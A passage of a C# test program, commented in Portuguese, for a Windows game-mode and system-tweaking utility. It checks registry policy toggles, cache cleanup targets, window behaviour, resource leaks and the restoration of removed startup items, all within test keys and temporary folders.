            Sistema.PreferirPlaca(jogo);
            string junto = placa();
            Sistema.DevolverPlaca();
            string voltou = placa();
            por("GpuPreference=1;");
            Sistema.PreferirPlaca(jogo);
            bool respeitou = placa() == "GpuPreference=1;" && !File.Exists(em("placa.txt"));
            por("GpuPreference=0;");
            Sistema.PreferirPlaca(jogo);
            por("GpuPreference=1;");
            Sistema.DevolverPlaca();
            Verificar(gravada == "GpuPreference=2;" && sumiuPlaca && junto == "SwapEffectUpgradeEnable=1;GpuPreference=2;" && voltou == "SwapEffectUpgradeEnable=1;" && respeitou && placa() == "GpuPreference=1;", "placa de vídeo do jogo volta ao que era e respeita a sua escolha");
        }
        finally { using (var k = Registry.CurrentUser.OpenSubKey(placas, true)) if (k != null) k.DeleteValue(jogo, false); if (!haviaChave) Registry.CurrentUser.DeleteSubKey(placas, false); }

        Verificar(new[] { @"\Device\HarddiskVolume3\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe", @"\Device\HarddiskVolume3\Users\a\AppData\Local\BraveSoftware\Update\BraveUpdate.exe", @"C:\Program Files (x86)\Google\GoogleUpdater\160.0.8193.0\updater.exe" }.All(Sistema.Atualizador)
            && !new[] { @"C:\Jogos\updater.exe", @"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe", @"C:\Program Files\Google\Chrome\Application\chrome.exe", @"C:\Windows\System32\wuauclt.exe", "" }.Any(Sistema.Atualizador), "só os atualizadores dos navegadores são segurados");
        Verificar(new[] { "AnyDesk", "TeamViewer", "UltraViewer_Desktop" }.All(Sistema.Essencial) && !Sistema.Essencial("anydeal"), "nunca fechar acesso remoto");
        Verificar(Sistema.LerData("") == null && Sistema.LerData("lixo") == null && Sistema.LerData("20251202000000.000000+000") == new DateTime(2025, 12, 2), "peça sem data não some da visão geral, e a data não cai um dia");
        Verificar(Sistema.NumerosBios("FH", new[] { "ALASKA - 1072009", "FH", "American Megatrends - 5001B" }, 5, 27) == "5.27, ALASKA - 1072009, American Megatrends - 5001B"
            && Sistema.NumerosBios("1.2", new[] { "DELL   - 1", null, "1.2", "DELL - 1" }, 255, 255) == "DELL - 1" && Sistema.NumerosBios("x", null, 0, 0) == "", "numeração completa da BIOS");

        // Todas as políticas de verdade, espelhadas numa chave deste teste: aplicar grava exatamente cada valor, e desfazer não deixa nenhum.
        var politicas = Sistema.PoliticasET();
        string funcoes = Sistema.Funcoes.Replace(@"HKLM:\", @"HKCU:\" + Chave + @"\Espelho\");
        Func<string[], object> espelho = v => { using (var k = Registry.CurrentUser.OpenSubKey(Chave + @"\Espelho\" + v[0])) return k == null ? null : k.GetValue(v[1]); };
        var valores = politicas.SelectMany(i => i.Valores).ToList();
        try
        {
            Ps("Invoke-Expression ([Console]::In.ReadToEnd())", funcoes + string.Join("\n", politicas.Select(i => i.Desligar)));
            var errados = valores.Where(v => !int.Parse(v[2]).Equals(espelho(v))).Select(v => v[1]).ToList();
            politicas.ForEach(i => Sistema.Examinar(i, "Enterprise", espelho, v => null, () => false));
            bool lidas = politicas.All(i => !i.Ativo);
            Ps("Invoke-Expression ([Console]::In.ReadToEnd())", funcoes + string.Join("\n", politicas.Select(i => i.Ligar)));
            var sobraram = valores.Where(v => espelho(v) != null).Select(v => v[1]).ToList();
            politicas.ForEach(i => Sistema.Examinar(i, "Enterprise", espelho, v => null, () => false));
            Verificar(errados.Count == 0 && lidas && sobraram.Count == 0 && politicas.All(i => i.Ativo), valores.Count + " valores de políticas: aplicar, ler e desfazer batem com o registro" + string.Join(", ", errados.Concat(sobraram)));
        }
        finally { Registry.CurrentUser.DeleteSubKeyTree(Chave, false); }

        // Limpeza: cada pasta que ela esvazia, uma a uma, tem de estar entre as previstas.
        string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData).ToLower(), win = Environment.GetFolderPath(Environment.SpecialFolder.Windows).ToLower();
        var alvos = Sistema.Limpeza().SelectMany(i => System.Text.RegularExpressions.Regex.Matches(i.Comando, "LimparPasta '((?:[^']|'')+)'").Cast<System.Text.RegularExpressions.Match>().Select(m => m.Groups[1].Value.Replace("''", "'").ToLower().TrimEnd('\\'))).ToList();
        var previstas = new[] { @"^" + System.Text.RegularExpressions.Regex.Escape(win) + @"\\(temp|softwaredistribution\\download|logs\\(cbs|dism|mosetup|windowsupdate))$", @"\\programdata\\microsoft\\windows\\wer\\report(archive|queue)$",
            "^" + System.Text.RegularExpressions.Regex.Escape(local) + @"\\(crashdumps|microsoft\\windows\\wer|(bravesoftware\\brave-browser|microsoft\\edge|google\\chrome)\\user data\\[^\\]+\\(cache|code cache|gpucache))$" };
        var deFora = alvos.Where(a => a != Path.GetTempPath().ToLower().TrimEnd('\\') && !previstas.Any(p => System.Text.RegularExpressions.Regex.IsMatch(a, p))).ToList();
        Verificar(alvos.Count > 8 && deFora.Count == 0, "limpeza só mexe nas " + alvos.Count + " pastas previstas" + string.Join(", ", deFora));

        // Recuperar pela cópia: uma tarefa e um atalho removidos voltam iguais.
        string nomeT = "OtimizadorCopia" + id;
        dynamic agenda = Activator.CreateInstance(Type.GetTypeFromProgID("Schedule.Service"));
        agenda.Connect();
        string inicioPasta = Environment.GetFolderPath(Environment.SpecialFolder.Startup), lnk = Path.Combine(inicioPasta, nomeT + ".lnk");
        try
        {
            dynamic d = agenda.NewTask(0), a = d.Actions.Create(0);
            a.Path = @"C:\Windows\System32\cmd.exe"; a.Arguments = "/c exit";
            agenda.GetFolder("\\").RegisterTaskDefinition(nomeT, d, 2, null, null, 3, null);
            dynamic atalho = ((dynamic)Activator.CreateInstance(Type.GetTypeFromProgID("WScript.Shell"))).CreateShortcut(lnk);
            atalho.TargetPath = @"C:\Windows\System32\cmd.exe"; atalho.Arguments = "/c exit"; atalho.Save();
            byte[] original = File.ReadAllBytes(lnk);
            Func<List<Item>> meus = () => Sistema.Partidas().Where(i => i.Nome == nomeT).ToList();
            var t = meus().Single(i => i.Chave == "\\" + nomeT);
            t.Copiar();
            agenda.GetFolder("\\").DeleteTask(nomeT, 0);
            string aviso = Sistema.RemoverPartidas(meus()); // sobrou o atalho
            bool saiu = meus().Count == 0;
            string removidos = em("removidos"), xml = Directory.GetFiles(removidos, "*.xml").Single(), copia = Directory.GetFiles(removidos, "*.lnk").Single();
            using (var p = Process.Start(new ProcessStartInfo("schtasks.exe", "/create /tn \"" + nomeT + "\" /xml \"" + xml + "\"") { UseShellExecute = false, CreateNoWindow = true })) p.WaitForExit();
            File.Copy(copia, lnk);
            var voltaram = meus();
            Verificar(saiu && aviso.StartsWith("Removidos: 1") && voltaram.Count == 2 && voltaram.All(i => i.Exame.Contains("cmd.exe /c exit")) && File.ReadAllBytes(lnk).SequenceEqual(original), "tarefa e atalho removidos voltam pela cópia");
        }
        finally { try { agenda.GetFolder("\\").DeleteTask(nomeT, 0); } catch (Exception) { } File.Delete(lnk); }
    }

    [DllImport("user32.dll")] static extern int GetGuiResources(IntPtr processo, int tipo);

    // Horas de uso em um minuto: relê as telas e entra e sai do modo jogo sem parar. O que cresce a cada volta apareceria aqui.
    static void TestarUsoLongo()
    {
        Application.EnableVisualStyles();
        System.Windows.Forms.WindowsFormsSynchronizationContext.AutoInstall = false;
        SynchronizationContext.SetSynchronizationContext(new WindowsFormsSynchronizationContext());
        Action<int> bombear = ms => { for (var w = Stopwatch.StartNew(); w.ElapsedMilliseconds < ms; Thread.Sleep(10)) Application.DoEvents(); };
        var eu = Process.GetCurrentProcess();
        var vigia = new Mutex(true, "Local\\OtimizadorVigia"); // para o relógio da janela achar que já há um vigia
        var j = new Janela { LerPontosAoAbrir = false };
        j.Show();
        var abas = j.Controls.OfType<TabControl>().Single();
        // Fora as que abrem o PowerShell ou o winget: levariam o minuto inteiro em poucas voltas.
        var telas = abas.TabPages.Cast<TabPage>().Where(t => ((Pagina)t.Tag).Renovar != null && !Regex(t.Text, "Desinstalar|Ajustes|Limpeza|risco|Restaura")).ToList();
        Func<double[]> medir = () =>
        {
            GC.Collect(); GC.WaitForPendingFinalizers(); GC.Collect();
            eu.Refresh();
            return new double[] { eu.PrivateMemorySize64 >> 20, eu.HandleCount, GetGuiResources(eu.Handle, 0), GetGuiResources(eu.Handle, 1), eu.Threads.Count };
        };
        int voltas = 0;
        Action<double> usar = segundos =>
        {
            for (var w = Stopwatch.StartNew(); w.Elapsed.TotalSeconds < segundos; voltas++)
            {
                var t = telas[voltas % telas.Count];
                abas.SelectedTab = t;
                var p = (Pagina)t.Tag;
                bombear(30);
                for (var espera = Stopwatch.StartNew(); (p.Ocupada || p.Renovando) && espera.Elapsed.TotalSeconds < 15;) bombear(20);
                var lendo = p.Renovar();
                for (var espera = Stopwatch.StartNew(); !lendo.IsCompleted && espera.Elapsed.TotalSeconds < 15;) bombear(20);
                j.MostrarJogos();
                j.Flutuante.Mostrar(voltas % 2 == 0);
                if (voltas % 4 == 0) { Sistema.SalvarLinhas("modojogo.txt", new[] { "teste" }); j.MostrarModoJogo(); Sistema.EncerrarModoJogo(); j.MostrarModoJogo(); }
            }
        };
        usar(20);
        var antes = medir();
        int aquecer = voltas;
        usar(30);
        var depois = medir();
        Console.WriteLine("       " + (voltas - aquecer) + " voltas. Memória " + antes[0] + " > " + depois[0] + " MB, identificadores " + antes[1] + " > " + depois[1] + ", desenho " + antes[2] + " > " + depois[2] + ", janelas " + antes[3] + " > " + depois[3] + ", linhas " + antes[4] + " > " + depois[4]);
        Verificar(voltas - aquecer > 20 && depois[0] - antes[0] < 12 && depois[1] - antes[1] < 60 && depois[2] - antes[2] < 25 && depois[3] - antes[3] < 25, "uso prolongado não acumula memória nem recursos do Windows");
        j.Flutuante.Mostrar(false);
        abas.SelectedIndex = 0;
        bombear(3000);
        Func<double> processador = () => { eu.Refresh(); var c = eu.TotalProcessorTime; var w = Stopwatch.StartNew(); while (w.Elapsed.TotalSeconds < 8) { Application.DoEvents(); Thread.Sleep(15); } eu.Refresh(); return (eu.TotalProcessorTime - c).TotalMilliseconds / w.Elapsed.TotalMilliseconds / Environment.ProcessorCount * 100; };
        double aberto = processador();
        j.Hide();
        double escondido = processador();
        Console.WriteLine("       processador do PC usado: " + aberto.ToString("N2") + "% com a janela aberta, " + escondido.ToString("N2") + "% escondida perto do relógio");
        Verificar(aberto < 2 && escondido < 1, "parado, o Otimizador quase não usa o processador");
        vigia.Dispose();
    }
    static bool Regex(string texto, string padrao) { return System.Text.RegularExpressions.Regex.IsMatch(texto, padrao); }

    // Janela pequena, botão na borda, confirmação e aviso de abrindo. Não para a área de trabalho nem liga o turbo de verdade.
    static void TestarJanela()
    {
        Application.EnableVisualStyles();
        System.Windows.Forms.WindowsFormsSynchronizationContext.AutoInstall = false;
        SynchronizationContext.SetSynchronizationContext(new WindowsFormsSynchronizationContext());
        Action<int> bombear = ms => { for (var w = Stopwatch.StartNew(); w.ElapsedMilliseconds < ms; Thread.Sleep(10)) Application.DoEvents(); };
        const System.Reflection.BindingFlags dentro = System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic;
        var j = new Janela { LerPontosAoAbrir = false };
        var vigia = new Mutex(true, "Local\\OtimizadorVigia"); // para o relógio da janela achar que já há um vigia
        Action<bool> modoJogo = sim => { if (sim) Sistema.SalvarLinhas("modojogo.txt", new[] { "teste" }); else Sistema.EncerrarModoJogo(); j.MostrarModoJogo(); };
        j.Show();
        bombear(200);

        // Começar normal, maximizada, em outro monitor ou minimizada, e voltar igual.
        foreach (var tela in Screen.AllScreens)
        {
            string onde = Screen.AllScreens.Length > 1 ? " (" + tela.DeviceName.TrimStart('\\', '.') + ")" : "";
            j.WindowState = FormWindowState.Normal;
            j.Bounds = new Rectangle(tela.WorkingArea.X + 40, tela.WorkingArea.Y + 30, 1000, 650);
            bombear(50);
            var lugar = j.Bounds;
            modoJogo(true);
            bool encolheu = j.Width < 700 && !j.MaximizeBox;
            modoJogo(false);
            Verificar(encolheu && j.Bounds == lugar && j.MaximizeBox, "janela normal encolhe e volta ao mesmo lugar" + onde);
            j.WindowState = FormWindowState.Maximized;
            bombear(50);
            modoJogo(true);
            encolheu = j.Width < 700 && j.WindowState == FormWindowState.Normal;
            modoJogo(false);
            bool voltou = j.WindowState == FormWindowState.Maximized && Screen.FromControl(j).DeviceName == tela.DeviceName;
            Verificar(encolheu && voltou && j.RestoreBounds == lugar, "janela maximizada encolhe e volta maximizada" + onde);
        }
        // Minimizada: não aparece sozinha por cima do jogo; ao restaurar, está pequena; no fim, volta maximizada como era.
        j.WindowState = FormWindowState.Minimized;
        bombear(50);
        modoJogo(true);
        bool quieta = j.WindowState == FormWindowState.Minimized;
        j.Abrir();
        j.MostrarModoJogo();
        bool pequena = j.WindowState == FormWindowState.Normal && j.Width < 700;
        modoJogo(false);
        Verificar(quieta && pequena && j.WindowState == FormWindowState.Maximized, "minimizada fica quieta, encolhe ao abrir e volta maximizada");
        j.WindowState = FormWindowState.Minimized;
        j.Abrir();
        Verificar(j.WindowState == FormWindowState.Maximized, "abrir pelo ícone devolve a janela maximizada");
        // O modo jogo começa e acaba com a janela minimizada.
        j.WindowState = FormWindowState.Minimized;
        modoJogo(true);
        modoJogo(false);
        j.Abrir();
        j.MostrarModoJogo();
        Verificar(j.WindowState == FormWindowState.Maximized && j.Controls.OfType<TabControl>().Single().Visible && j.MaximizeBox, "modo jogo que começou e acabou minimizado não muda a janela");
        // Escondida perto do relógio.
        j.WindowState = FormWindowState.Normal;
        j.Bounds = new Rectangle(60, 60, 1000, 650);
        j.Hide();
        modoJogo(true);
        j.Abrir();
        j.MostrarModoJogo();
        pequena = j.Visible && j.Width < 700;
        modoJogo(false);
        Verificar(pequena && j.Bounds == new Rectangle(60, 60, 1000, 650), "escondida, abre pequena no jogo e volta igual");

        // Aviso de abrindo: some em 1 minuto mesmo que o jogo não seja reconhecido.
        modoJogo(true);
        var situacao = j.Controls.OfType<TableLayoutPanel>().Single().Controls.OfType<Label>().First(l => l.Text.StartsWith("●"));
        string abrindo = situacao.Text;
        var campo = typeof(Janela).GetField("abrindo", dentro);
        Action<int> passaram = s => { var w = new Stopwatch(); typeof(Stopwatch).GetField("elapsed", dentro).SetValue(w, s * Stopwatch.Frequency); campo.SetValue(j, w); j.MostrarModoJogo(); };
        passaram(58);
        string quase = situacao.Text;
        passaram(61);
        Verificar(abrindo.StartsWith("● Abrindo") && quase.StartsWith("● Abrindo") && situacao.Text == "● Modo turbo ligado", "aviso de abrindo sai depois de 1 minuto");
        // Atalho quebrado, atalho de loja e arquivo que sumiu: continua esperando, sem erro.
        bool semErro = true;
        foreach (string a in new[] { @"C:\nao existe\x.lnk", @"C:\nao existe\x.url", @"C:\nao existe\x.exe" }) { Sistema.SalvarLinhas("modojogo.txt", new[] { a }); semErro &= !Sistema.JogoApareceu(); }
        Verificar(semErro, "atalho quebrado ou de loja continua esperando o jogo aparecer");
        modoJogo(false);

        // Jogo que travou: tirar ou devolver a moldura da janela dele não pode travar o Otimizador junto, senão a área de trabalho não volta.
        using (var p = Process.Start(new ProcessStartInfo(Application.ExecutablePath, "--travado") { UseShellExecute = false, CreateNoWindow = true }))
        {
            for (int i = 0; i < 50 && p.MainWindowHandle == IntPtr.Zero; i++) { Thread.Sleep(50); p.Refresh(); }
            var janela = p.MainWindowHandle;
            Sistema.Encher(janela, Screen.PrimaryScreen.Bounds); // ainda responde
            bool encheu = false;
            for (int i = 0; i < 10 && !encheu; i++) { Thread.Sleep(50); encheu = Sistema.Encheu(janela, Screen.PrimaryScreen.Bounds); }
            Thread.Sleep(1200); // já travou
            var volta = System.Threading.Tasks.Task.Run(() => Sistema.EncerrarModoJogo());
            bool rapido = volta.Wait(3000);
            Verificar(encheu && rapido, "jogo travado não prende o encerramento do modo jogo" + (encheu ? "" : " (a janela do teste não encheu a tela)"));
            p.Kill();
            volta.Wait();
        }

        // Botão na borda: em cada monitor, nos quatro lados e nos quatro cantos, sem sair da tela dele.
        var b = j.Flutuante;
        b.Mostrar(true);
        foreach (var tela in Screen.AllScreens)
        {
            var w = tela.WorkingArea;
            string ruins = "";
            foreach (int x in new[] { 0, 1, 2 }) foreach (int y in new[] { 0, 1, 2 })
            {
                if (x == 1 && y == 1) continue;
                b.Arrastar(new Point(x == 0 ? w.Left : x == 1 ? w.Left + w.Width / 2 : w.Right - 1, y == 0 ? w.Top : y == 1 ? w.Top + w.Height / 2 : w.Bottom - 1));
                b.Mostrar(true);
                bool encosta = b.Left == w.Left || b.Right == w.Right || b.Top == w.Top || b.Bottom == w.Bottom;
                if (!encosta || !w.Contains(b.Bounds) || b.Width < 8 || b.Height < 8) ruins += " " + x + "," + y + "=" + b.Bounds;
            }
            Verificar(ruins == "", "botão nos quatro lados e cantos de " + tela.DeviceName.TrimStart('\\', '.') + ruins);
        }
        // Monitor que foi desconectado: o botão vai para o principal, no mesmo lado.
        Sistema.SalvarLinhas("botao.txt", new[] { "sim|1|0.5|\\\\.\\DISPLAY9" });
        using (var sumido = new BotaoDesligar())
        {
            sumido.Mostrar(true);
            Verificar(Screen.PrimaryScreen.Bounds.Contains(sumido.Bounds) && sumido.Right == Screen.PrimaryScreen.WorkingArea.Right, "monitor desconectado: o botão vai para o principal");
            sumido.Mostrar(false);
        }

        // Confirmação: clique duplo faz uma pergunta só; com outra pergunta aberta, não abre uma segunda.
        Sistema.SalvarLinhas("turbo.txt", new[] { "", "Desativado" });
        Func<List<IntPtr>> perguntas = () =>
        {
            var l = new List<IntPtr>();
            for (IntPtr h = IntPtr.Zero; (h = FindWindowExW(IntPtr.Zero, h, "#32770", j.Text)) != IntPtr.Zero;) { int dono; GetWindowThreadProcessId(h, out dono); if (dono == Process.GetCurrentProcess().Id) l.Add(h); }
            return l;
        };
        int maximo = 0, total = 0;
        bool respondeu = false;
        using (var espia = new System.Windows.Forms.Timer { Interval = 100, Enabled = true })
        {
            int voltas = 0;
            espia.Tick += (s, e) =>
            {
                var abertas = perguntas();
                maximo = Math.Max(maximo, abertas.Count);
                if (abertas.Count == 0) { voltas = 0; return; }
                if (++voltas == 2) { total++; b.AoClicar(); j.Flutuante.AoClicar(); } // clica de novo com a pergunta aberta
                if (voltas == 5) { respondeu = true; foreach (var h in abertas) PostMessageW(h, 0x111, (IntPtr)7, IntPtr.Zero); }
            };
            b.AoClicar();
            bombear(600);
        }
        Verificar(respondeu && maximo == 1 && total == 1 && Sistema.TurboLigado, "clicar de novo com a pergunta aberta não abre outra, e Não mantém o turbo");
        File.Delete(Path.Combine(Sistema.Pasta, "turbo.txt"));
        b.Mostrar(false);

        // Arquivos estragados: a janela inteira precisa abrir assim mesmo.
        foreach (var a in new[] { "modojogo.txt", "jogos.txt", "resolucao.txt", "placa.txt", "resultado.txt", "fps.txt", "excecoes.txt", "botao.txt", "monitor.txt", "turbo.txt" }) File.WriteAllBytes(Path.Combine(Sistema.Pasta, a), new byte[200]);
        string falha = "";
        try { using (var outra = new Janela { LerPontosAoAbrir = false }) falha = Sistema.ModoJogo ? "modo jogo ficou ligado" : ""; } catch (Exception x) { falha = x.ToString(); }
        Verificar(falha == "", "a janela abre com todos os arquivos zerados por uma queda de energia " + falha);
        foreach (var a in Directory.GetFiles(Sistema.Pasta)) File.Delete(a);

        // O Windows avisa que vai desligar: o modo jogo acaba, energia e animações voltam e nada segura o desligamento.
        while (j.Ocupado() != null) bombear(50);
        Sistema.SalvarLinhas("turbo.txt", new[] { "", "Desativado", "Fax" });
        Sistema.SalvarLinhas("modojogo.txt", new[] { "teste" });
        IntPtr pode = SendMessageW(j.Handle, 0x11, IntPtr.Zero, IntPtr.Zero); // vai desligar?
        bool acabou = !Sistema.ModoJogo;
        SendMessageW(j.Handle, 0x16, (IntPtr)1, IntPtr.Zero); // está desligando
        Verificar(pode != IntPtr.Zero && acabou && string.Join("|", Sistema.LerLinhas("turbo.txt")) == "|Desativado|Fax", "desligar o PC no modo jogo devolve tudo sem segurar o Windows");
        vigia.Dispose();
    }

    [STAThread]
    static void Main(string[] args)
    {
        if (args.Length == 1 && args[0] == "--simular") { Environment.ExitCode = Sistema.ServirSimulacao(); return; }
        if (args.Length == 2 && args[0] == "--fps") { Environment.ExitCode = Sistema.ServirFps(int.Parse(args[1])); return; } // aberto pelo painel, como no programa de verdade
        if (args.Length == 1 && args[0] == "--dormir") { new System.Windows.Forms.Form().CreateControl(); Thread.Sleep(30000); return; }
        if (args.Length == 1 && args[0] == "--jogo-falso") { Application.Run(new Form { Text = "Jogo & falso", FormBorderStyle = FormBorderStyle.None, WindowState = FormWindowState.Maximized, Opacity = 0 }); return; }
        if (args.Length == 1 && args[0] == "--travado") // janela de jogo que para de responder
        {
            var f = new Form { Text = "Jogo travado", Size = new Size(700, 520), Opacity = 0.01 };
            var t = new System.Windows.Forms.Timer { Interval = 300, Enabled = true };
            t.Tick += (s, e) => { if (f.Width >= Screen.PrimaryScreen.Bounds.Width) Thread.Sleep(15000); };
            Application.Run(f);
            return;
        }
        // Dados numa pasta própria: um Otimizador aberto não vê os arquivos do teste, e as listas do usuário ficam intactas.
        Sistema.Pasta = Path.Combine(Path.GetTempPath(), "otimizador-dados-" + Process.GetCurrentProcess().Id);
        AppDomain.CurrentDomain.ProcessExit += (s, e) => { if (Directory.Exists(Sistema.Pasta)) Directory.Delete(Sistema.Pasta, true); };
        if (args.Length == 2 && args[0] == "--gravar") { Sistema.Pasta = args[1]; for (int i = 0; ; i++) Sistema.SalvarLinhas("turbo.txt", Enumerable.Repeat((i % 10).ToString(), 500).Concat(new[] { "fim" })); }
        if (args.Length == 1 && args[0] == "--estado") { TestarEstado(); return; }
        if (args.Length == 1 && args[0] == "--janela") { TestarJanela(); return; }
        if (args.Length == 1 && args[0] == "--longo") { TestarUsoLongo(); return; }
        if (args.Length > 0 && args[0].StartsWith("--")) return; // o relógio da janela tentou abrir o vigia
        if (args.Length > 0) { TestarTelas(args); return; }
        var abertos = Sistema.Abertos();
        Verificar(abertos.Count > 0 && !abertos.Any(i => i.Nome == "explorer" || i.Nome == "svchost" || i.Nome == "Teste"), "abertos sem processos do Windows");
        Verificar(Sistema.Recursos().Any(i => i.Ligar != null), "lista de recursos");
        var apps = Sistema.Apps();
        Verificar(apps.Count > 0 && !apps.Any(i => i.Nome.Contains("WindowsStore")), "apps sem a Loja");
        Verificar(apps[0].Nome == "Microsoft Edge" && apps[1].Nome == "Cortana" && apps[0].Acao != null && apps.Count(i => i.Nome.Contains("MicrosoftEdge") || i.Nome.Contains("549981C3F5F10")) == 0, "Edge e Cortana na lista de desinstalar");
        Console.WriteLine("       Edge: " + apps[0].Status + "; Cortana: " + apps[1].Status);
        if (apps[1].Status == "Não instalado") Verificar(Sistema.Desinstalar(apps[1]).Contains("não está instalado"), "desinstalar o que não existe só avisa");
        Verificar(string.Join("~", Sistema.LinhaDesinstalar("MsiExec.exe /I{A-1}")) == "MsiExec.exe~/X{A-1}"
            && string.Join("~", Sistema.LinhaDesinstalar(@"C:\Program Files\WinRAR\uninstall.exe")) == @"C:\Program Files\WinRAR\uninstall.exe~"
            && string.Join("~", Sistema.LinhaDesinstalar("\"C:\\a b\\u.exe\" /I{A-1} /x")) == @"C:\a b\u.exe~/I{A-1} /x", "linha do desinstalador");
        TestarProgramas();
        TestarJogoAberto();
        // Desinstalador falso, numa pasta criada aqui: confere os parâmetros, o arquivo temporário e a arrumação no fim.
        string edge = Path.Combine(Path.GetTempPath(), "otimizador edge " + Process.GetCurrentProcess().Id);
        Directory.CreateDirectory(edge + "\\apps");
        try
        {
            File.WriteAllText(edge + "\\setup.cmd", "@if exist \"%~dp0apps\\Microsoft.MicrosoftEdge_8wekyb3d8bbwe\\MicrosoftEdge.exe\" echo %*> \"%~dp0rodou.txt\"");
            Ps("Invoke-Expression ([Console]::In.ReadToEnd())", Sistema.MontarAdmin(new[] { Sistema.ComandoEdge(edge + "\\setup.cmd", edge + "\\apps") }));
            string rodou = File.Exists(edge + "\\rodou.txt") ? File.ReadAllText(edge + "\\rodou.txt") : "";
            Verificar(rodou.Contains("--force-uninstall") && !rodou.Contains("delete-profile") && !rodou.Contains("webview") && Directory.GetDirectories(edge + "\\apps").Length == 0, "desinstalador do Edge recebe os parâmetros e não deixa sobra");
        }
        finally { Directory.Delete(edge, true); }
        Console.WriteLine("       desempenho máximo ativo: " + Sistema.DesempenhoMaximoAtivo() + "; " + Sistema.Memoria());
        Verificar(Sistema.PlanoMaximo("GUID: 381b4222-f694-41f0-9685-ff5bb260df2e  (Equilibrado) *\r\nGUID: 0127042a-46df-4348-b387-584338dda504  (Desempenho M\uFFFDximo)") == "0127042a-46df-4348-b387-584338dda504"
            && Sistema.PlanoMaximo("GUID: 8c5e7fda-e8bf-4a96-9a85-a6e23a8c635c  (Alto desempenho)") == null && Sistema.PlanoMaximo("GUID: 0717a1ad-0000-4d45-9e5e-6d6178696d6f  (Maximales)") != null, "achar o plano Desempenho Máximo");

        try
        {
            Sistema.ItemLoja("x", Chave, 2).Direto(false);
            Verificar((int)Lido("State") == 1, "desativar app da Loja");
            Sistema.ItemLoja("x", Chave, 1).Direto(true);
            Verificar((int)Lido("State") == 2, "reativar app da Loja");
            Sistema.InverterRecursos(new[] { Sistema.Registro("r", Chave, "r", "", "") }.ToList());
            Verificar((int)Lido("r") == 0, "desativar recurso");
            var dois = Sistema.Registro("r", Chave, "r", "", "", Chave + "|s");
            bool meio = dois.Ativo;
            dois.Direto(false);
            Verificar(meio && (int)Lido("s") == 0 && !Sistema.Registro("r", Chave, "r", "", "", Chave + "|s").Ativo, "recurso com dois valores só fica desativado com os dois");
        }
        finally { Registry.CurrentUser.DeleteSubKeyTree(Chave, false); }

        // Comandos de administrador: só confere a sintaxe, sem executar.
        var trocas = Sistema.Recursos().Concat(Sistema.PoliticasET()).Concat(Sistema.Risco()).Where(i => i.Ligar != null).ToList();
        var comandos = trocas.SelectMany(i => new[] { i.Ligar, i.Desligar }).Where(c => c != null).Concat(Sistema.Limpeza().Select(i => i.Comando))
            .Concat(new[] { Sistema.ComandoListar(), Sistema.ComandoCriar("d'água"), Sistema.ComandoVoltar(1), Sistema.ComandoExcluir(new[] { 1, 2 }), Sistema.TempWindows(), Sistema.LogsWindows(), Sistema.ComandoEdge(@"C:\d'água\setup.exe", @"C:\x") }).ToList();
        string roteiro = Sistema.MontarAdmin(comandos);
        Verificar(trocas.Count > 33 && Ps("[void][ScriptBlock]::Create([Console]::In.ReadToEnd())", roteiro) == 0, "sintaxe de " + comandos.Count + " comandos");
        // Limite de uma linha de comando do Windows, com todos os itens marcados de uma vez.
        Verificar(Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes(Sistema.MontarAdmin(Sistema.PoliticasET().Select(i => i.Desligar)))).Length < 32000, "tamanho do comando");
        var ajustes = Sistema.Recursos();
        foreach (var i in ajustes) Console.WriteLine("       " + i.Nome + ": " + i.Status + " | " + i.Detalhe + " | " + i.Extra);
        Verificar(ajustes.Select(i => i.Nome).Distinct().Count() == ajustes.Count && ajustes.All(i => i.Detalhe != "" && i.Status != ""), ajustes.Count + " ajustes, todos com ganho");
        var politicas = Sistema.PoliticasET();
        Verificar(politicas.Count > 28 && politicas.Select(i => i.Nome).Distinct().Count() == politicas.Count && politicas.All(i => i.Detalhe != "" && i.Extra != "" && i.Desligar != ""), politicas.Count + " políticas com ganho e risco");

        // Conferência das políticas, com registro, edição e respostas do Windows simulados.
        Func<string, string, bool, int?, bool?, string> exame = (valor, edicao, gravado, vigor, automatico) =>
        {
            var i = politicas.Single(x => x.Valores.Any(v => v[1] == valor));
            Sistema.Examinar(i, edicao, x => gravado ? (object)int.Parse(x[2]) : null, v => v == valor ? vigor : null, () => automatico);
            return i.Status + "|" + i.Aviso;
        };
        foreach (var i in politicas) Console.WriteLine("       " + i.Nome + ": " + i.Status + " [" + i.Aviso + "]");
        Verificar(politicas.All(i => i.Aviso != "" && i.Exame.Contains(i.Valores[0][1])), "toda política é conferida e mostra o registro");
        Verificar(exame("AllowCloudSearch", "Core", false, 1, null) == "Ativo|⚠ Sem garantia no Home" && exame("AllowCloudSearch", "Professional", false, 1, null) == "Ativo|Compatível", "aviso conforme a edição");
        Verificar(exame("AllowCloudSearch", "Core", true, 0, null).StartsWith("Desativado|✔") && exame("AllowCloudSearch", "Professional", true, 1, null) == "Gravado|⚠ O Windows ainda não leu", "valor em vigor ou ainda não lido");
        Verificar(exame("NoAutoUpdate", "Core", true, null, true).StartsWith("Sem efeito|✖") && exame("NoAutoUpdate", "Professional", true, null, false).StartsWith("Desativado|✔") && exame("NoAutoUpdate", "Core", true, null, null).StartsWith("Gravado|⚠"), "Windows Update ignorou, obedeceu ou não respondeu");
        Verificar(exame("DisableSoftLanding", "Professional", true, null, null).StartsWith("Gravado|⚠ Só vale") && !exame("DisableSoftLanding", "Enterprise", true, null, null).Contains("⚠"), "política só de empresa");
        Verificar(exame("AllowTelemetry", "Core", true, null, null).StartsWith("Reduzido|") && exame("StartupBoostEnabled", "Core", true, null, null) == "Gravado|O Edge lê ao abrir", "telemetria e Edge");
        var doEdge = politicas.Single(x => x.Nome.StartsWith("Edge: pré"));
        foreach (bool gravado in new[] { false, true })
        {
            Sistema.Examinar(doEdge, "Professional", x => gravado ? (object)int.Parse(x[2]) : null, v => null, () => null, false);
            Verificar(doEdge.Status == (gravado ? "Gravado" : "Ativo") && doEdge.Aviso == "⚠ O Edge não está instalado", "avisa que a política do Edge não vale sem o Edge" + (gravado ? " (gravada)" : ""));
        }
        var metade = politicas.Single(x => x.Nome == "Coleta de dados");
        Sistema.Examinar(metade, "Core", x => x == metade.Valores[0] ? (object)0 : null, v => null, () => null);
        Verificar(metade.Ativo && metade.Aviso.StartsWith("⚠ Só 1 de"), "política gravada pela metade");
        // Dois itens que gravam o mesmo valor bagunçariam o status um do outro.
